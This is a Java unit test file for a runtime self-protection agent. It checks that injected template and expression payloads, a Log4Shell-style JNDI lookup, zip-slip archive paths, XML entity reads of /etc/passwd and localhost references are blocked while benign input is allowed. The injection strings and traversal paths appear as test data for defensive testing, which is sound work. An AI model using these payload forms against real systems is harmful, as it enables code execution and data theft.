package io.ohmyrasp.agent.hook;

import static org.junit.jupiter.api.Assertions.assertEquals;

import example.Engine;
import io.ohmyrasp.agent.core.Content;
import io.ohmyrasp.agent.fake.FakeRequest;
import io.ohmyrasp.agent.observe.Checkpoint;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.function.Executable;

/** What scripts, expressions and data decide while something of theirs is at work. */
class ScriptsTest extends ProgramTest {
  private static final String SCRIPT = "new ProcessBuilder(\"uptime\").start() // canary";

  /** An engine of the program is given {@code text} and does {@code work} while it is at it. */
  private static void runs(String engine, String text, Executable work) throws Throwable {
    var thrown = Engine.evaluate(() -> {
      OhMyRaspHooks.beforeEvaluate(engine, text);
      try {
        work.execute();
        return null;
      } catch (Throwable failure) {
        return failure;
      }
    });
    if (thrown != null) throw thrown;
  }

  private static void uptime() {
    start("uptime");
  }

  @Test
  void anExpressionThatARequestBroughtMayNotEvenBeEvaluated() {
    var request = FakeRequest.get("/page?name=%40demo.Tools%40go(1)");
    serve(request, () -> refused(() -> runs("ognl", "@demo.Tools@go(1)", () -> {})));
    assertEquals(List.of("write_code block"), events());
    serve(request, () -> allowed(() -> runs("ognl", "user.name", () -> {})));
  }

  /** OGNL undoes this before it looks for the end of a text in quotes. */
  @Test
  void aQuoteMayBeWrittenAsANumber() {
    String sent = "label\\u0027+@demo.Tools@go(1)+\\u0027";
    var request = FakeRequest.form("/page").with("label", sent);
    serve(request, () -> {
      request.getParameter("label");
      refused(() -> runs("ognl", "%{'" + sent + "'}", () -> {}));
      allowed(() -> runs("ognl", "%{'" + "caf\\u00e9" + "'}", () -> {}));
    });
    assertEquals(List.of("write_code block"), events());
  }

  /** What is a call to one engine is text for the reader of another, and a quote ends where the engine says it does. */
  @Test
  void everyEngineReadsItsOwnLanguage() {
    Map<String, String> calls = Map.of(
        "template", "${demo.go(1)}", "el", "${demo.go(1)}", "velocity", "#set($a = '\\') $demo.go(1) #set($b = '')", "pebble", "{{ demo.go(1) }}",
        "jinjava", "{% set a = demo.go(1) %}", "handlebars", "{{demo.go(1)}}", "rythm", "@demo.go(1)", "spel", "'\\' + demo.go(1) + ''");
    calls.forEach((engine, text) -> {
      sends(text, () -> refused(() -> runs(engine, text, () -> {})));
      assertEquals("write_code block", events().get(events().size() - 1), engine);
    });
    String mail = "Write to kim@example.com (sales), or @ us";
    sends(mail, () -> {
      for (String engine : List.of("template", "velocity", "pebble", "jinjava", "handlebars")) allowed(() -> runs(engine, mail, () -> {}));
    });
    String script = "# don't\nname = ''; demo.go(1); ''";
    for (String engine : List.of("python", "ruby")) sends("'; demo.go(1); '", () -> refused(() -> runs(engine, script, () -> {})));
    assertEquals(calls.size() + 2, events().size());
  }

  private void sends(String text, Executable work) {
    var request = FakeRequest.form("/page").with("text", text);
    serve(request, () -> {
      request.getParameter("text");
      work.execute();
    });
  }

  @Test
  void aPathThroughADocumentCallsNothingButItsOwnFunctions() {
    var request = FakeRequest.get("/items?where=//exec(tools,%27uptime%27)&by=//item[@id=17]/name");
    serve(request, () -> {
      refused(() -> runs("jxpath", "//exec(tools,'uptime')", () -> {}));
      allowed(() -> runs("jxpath", "//item[@id=17]/name", () -> {}));
    });
    assertEquals(List.of("write_code block"), events());
  }

  @Test
  void anExpressionOfTheProgramStartsNoProgram() {
    serve(FakeRequest.get("/page"), () -> {
      refused(() -> runs("ognl", "@demo.Tools@start('uptime')", ScriptsTest::uptime));
      assertEquals("start_program", last().choice().name().toLowerCase());
    });
    assertEquals(List.of("start_program block"), events());
    // It is over when the engine is done, and then the program works for itself.
    serve(FakeRequest.get("/page"), () -> {
      runs("ognl", "user.name", () -> {});
      allowed(ScriptsTest::uptime);
    });
    assertEquals(1, events().size());
  }

  @Test
  void whatAnEngineWorkedOnBeforeIsOver() throws Throwable {
    var askedFor = new ArrayList<Content>();
    Checkpoint.witness = (seen, verdict) -> askedFor.add(seen.content());
    // A method that works on one text after the other is on the stack each time.
    for (String expression : List.of("user.name", "order.price")) runs("ognl", expression, () -> {});
    assertEquals(Arrays.asList(null, null), askedFor);
  }

  @Test
  void theOuterOneIsAtWorkAgainWhenTheInnerOneIsDone() throws Throwable {
    var askedFor = new ArrayList<String>();
    Checkpoint.witness = (seen, verdict) -> askedFor.add(seen.content() == null ? null : seen.content().text());
    runs("velocity", "$outer", () -> {
      uptime();
      runs("velocity", "$inner", ScriptsTest::uptime);
      uptime();
    });
    assertEquals(Arrays.asList(null, "$outer", "$outer", "$inner", "$outer"), askedFor);
  }

  /** Velocity reads a template in one method, forgets the text, and runs it later. */
  @Test
  void aTemplateIsKnownWhenItRunsLater() {
    var tree = new Object();
    var sent = FakeRequest.form("/preview").with("page", "#set($a = 1) $demo.show($a)").user("admin");
    var askedFor = new ArrayList<Content>();
    serve(sent, () -> {
      runs("velocity", sent.getParameter("page"), () -> OhMyRaspHooks.afterReading(tree));
      Checkpoint.witness = (seen, verdict) -> askedFor.add(seen.content());
      Engine.evaluate(() -> {
        OhMyRaspHooks.beforeWorkingOnPart(tree);
        uptime();
        // Nobody knows this part of it. The template is still at work.
        Engine.compile(() -> {
          OhMyRaspHooks.beforeWorkingOnPart(new Object());
          uptime();
          return null;
        });
        // Another engine runs something of its own, and we have not seen the text of that.
        Engine.compile(() -> {
          OhMyRaspHooks.beforeWorkingOn(new Object());
          uptime();
          return null;
        });
        return null;
      });
    });
    String page = "#set($a = 1) $demo.show($a)";
    assertEquals(List.of(page, page, ""), askedFor.stream().map(Content::text).toList());
  }

  @Test
  void theInnermostOneAnswers() {
    serve(FakeRequest.get("/page"), () -> {
      // A script of the program may start one. An expression in it may not.
      allowed(() -> runs("groovy", SCRIPT, ScriptsTest::uptime));
      refused(() -> runs("groovy", SCRIPT, () -> inner("ognl", "tools.start('uptime')", ScriptsTest::uptime)));
      allowed(() -> runs("groovy", SCRIPT, () -> {
        inner("ognl", "user.name", () -> {});
        uptime();
      }));
    });
  }

  private static void inner(String engine, String text, Executable work) throws Throwable {
    var thrown = Engine.compile(() -> {
      OhMyRaspHooks.beforeEvaluate(engine, text);
      try {
        work.execute();
        return null;
      } catch (Throwable failure) {
        return failure;
      }
    });
    if (thrown != null) throw thrown;
  }

  @Test
  void aScriptOfTheProgramIsWrittenDownAndOneFromOutsideIsRefused() {
    serve(FakeRequest.get("/jobs"), () -> allowed(() -> runs("groovy", SCRIPT, ScriptsTest::uptime)));
    assertEquals(List.of("start_program log"), events());
    // Without a request it is a job, and nobody is there who could have asked for it.
    allowed(() -> runs("groovy", SCRIPT, ScriptsTest::uptime));
    assertEquals(1, events().size());

    var sent = FakeRequest.form("/console").with("script", SCRIPT);
    serve(sent, () -> refused(() -> runs("groovy", sent.getParameter("script"), ScriptsTest::uptime)));
    assertEquals("start_program block", events().get(events().size() - 1));
  }

  @Test
  void anEngineThatSaysNothingIsNotBlamedForWhatAnotherRequestRan() {
    serve(FakeRequest.get("/page"), () -> runs("ognl", "@demo.Tools@start('uptime')", () -> {}));
    serve(FakeRequest.get("/page"), () -> allowed(() -> Engine.evaluate(() -> {
      uptime();
      return null;
    })));
  }

  @Test
  void whoWasLetInMayUseTheConsole() {
    var sent = FakeRequest.form("/console").with("script", SCRIPT).user("admin");
    serve(sent, () -> allowed(() -> runs("groovy", sent.getParameter("script"), ScriptsTest::uptime)));
    assertEquals(List.of("write_code log", "start_program log"), events());
  }

  @Test
  void aNameThatStandsInATextIsLookedUpForWhoeverWroteTheText() {
    var request = FakeRequest.get("/login").header("X-Name", "${jndi:ldap://192.0.2.9/a}");
    serve(request, () -> refused(() -> Engine.evaluate(() -> {
      OhMyRaspHooks.beforeSubstitute("jndi:ldap://192.0.2.9/a");
      OhMyRaspHooks.beforeLookup("ldap://192.0.2.9/a");
      return null;
    })));
    assertEquals(List.of("load_code block"), events());
  }

  @Test
  void anEntryOfAnArchiveStaysInItsDirectory() {
    var archive = new Object();
    OhMyRaspHooks.afterZipEntryRead(new java.util.zip.ZipEntry("../../home/shop/notes.txt"), archive);
    var refusal = refused(() -> OhMyRaspHooks.beforeWrite("/srv/data/../../home/shop/notes.txt"));
    assertEquals("write_elsewhere", refusal.detection().algorithm());
    assertEquals("archive", refusal.detection().details().get("decision_basis"));
    // The next entry is a good one, and after the last the program writes what it likes.
    OhMyRaspHooks.afterZipEntryRead(new java.util.zip.ZipEntry("notes.txt"), archive);
    allowed(() -> OhMyRaspHooks.beforeWrite("/srv/data/notes.txt"));
    OhMyRaspHooks.afterZipLookup(new Object(), "../../home/shop/notes.txt", archive);
    refused(() -> OhMyRaspHooks.beforeWrite("/srv/data/../../home/shop/notes.txt"));
    OhMyRaspHooks.closeArchiveReader(archive);
    allowed(() -> OhMyRaspHooks.beforeWrite("/srv/data/../other/job"));
  }

  /** A member as a library calls it that reads archives by itself. */
  public record Member(String getFileName) {}

  @Test
  void aMemberCountsUntilTheProgramGoesOnInTheArchive() {
    var archive = new Object();
    OhMyRaspHooks.beforeMember(new Member("../../home/shop/notes.txt"), archive);
    // To write the file, the program needs a class for the first time, which comes out of another archive.
    OhMyRaspHooks.afterZipLookup(new Object(), "shop/Copy.class", new Object());
    refused(() -> OhMyRaspHooks.beforeWrite("/srv/data/../../home/shop/notes.txt"));
    // Some libraries have a new reader for each member.
    OhMyRaspHooks.beforeMember(new Member("notes.txt"), new Object());
    allowed(() -> OhMyRaspHooks.beforeWrite("/srv/data/../../home/shop/notes.txt"));
    OhMyRaspHooks.beforeMember(new Member("../../home/shop/notes.txt"), archive);
    OhMyRaspHooks.beforeMember(null, archive);
    allowed(() -> OhMyRaspHooks.beforeWrite("/srv/data/../../home/shop/notes.txt"));
  }

  @Test
  void aDocumentMayNotBringInAPrivateFile() throws Exception {
    var file = java.net.URI.create("file:/etc/passwd").toURL();
    var refusal = refused(() -> OhMyRaspHooks.beforeEntity(file, "a", null));
    assertEquals("read_private", refusal.detection().algorithm());
    assertEquals("document", refusal.detection().details().get("decision_basis"));
    allowed(() -> OhMyRaspHooks.beforeEntity(file, "[xml]", null));
  }

  @Test
  void aPageMayShowPicturesFromAnywhereButHere() {
    var request = FakeRequest.form("/print").with("page",
        "<img src='https://cdn.example.com/logo.png'><img src='http://localhost:8080/status'><img src='file:/home/shop/orders.png'><img src='img/tea.png'>");
    serve(request, () -> {
      request.getParameter("page");
      allowed(() -> OhMyRaspHooks.beforeReference("https://cdn.example.com/logo.png", null));
      allowed(() -> OhMyRaspHooks.beforeReference("img/tea.png", "file:///srv/pages/"));
      allowed(() -> OhMyRaspHooks.beforeReference("data:image/png;base64,AAAA", null));
      refused(() -> OhMyRaspHooks.beforeReference("http://localhost:8080/status", null));
      refused(() -> OhMyRaspHooks.beforeReference("file:/home/shop/orders.png", "file:/srv/pages/"));
    });
  }

  @Test
  void aStylesheetOfTheProgramMayBeInPieces() {
    allowed(() -> OhMyRaspHooks.beforeReference("../common/base.xsl", "file:/srv/app/xsl/sheet.xsl"));
    refused(() -> OhMyRaspHooks.beforeReference("/etc/passwd", "file:/srv/app/xsl/sheet.xsl"));
  }
}
